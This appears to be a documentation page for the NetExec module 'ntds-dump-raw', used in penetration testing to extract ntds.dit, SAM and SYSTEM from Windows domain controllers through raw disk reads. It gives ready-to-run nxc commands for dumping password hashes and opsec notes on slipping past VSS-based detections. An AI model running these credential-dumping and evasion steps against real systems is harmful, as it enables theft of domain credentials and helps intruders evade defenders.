# ntds-dump-raw

`Admin-tier` · protocols: `smb`, `wmi`, `winrm` · category: Credential Dumping

Extracting the ntds.dit, SAM, and SYSTEM files from DC by accessing the raw hard drive.

- **Phase:** `credential-access`
- **Requires:** admin-cred-dc
- **Produces:** ntds

## Opsec

Reads the raw disk (NTFS parsing) to pull ntds.dit/SAM/SYSTEM without VSS; avoids some VSS-based detections but reads raw $MFT/partition structures, which some EDR flags.

## Notes

Use when vss/drsuapi NTDS dumping is blocked or monitored.

## Module options

```text
TARGET: Specify the source from which the hashes will be extracted [NTDS, SAM, LSA] or any combination of them
Usage: nxc smb $IP -u Username -p Password -M ntds-dump-raw -o TARGET=SAM
       nxc smb $IP -u Username -p Password -M ntds-dump-raw -o TARGET=NTDS,LSA,SAM
$IP can be a Domain Controller or a regular Windows machine.
```

## Example

```bash
nxc smb <target> -u user -p pass -M ntds-dump-raw
```

Source: `nxc/modules/ntds-dump-raw.py` (601 lines)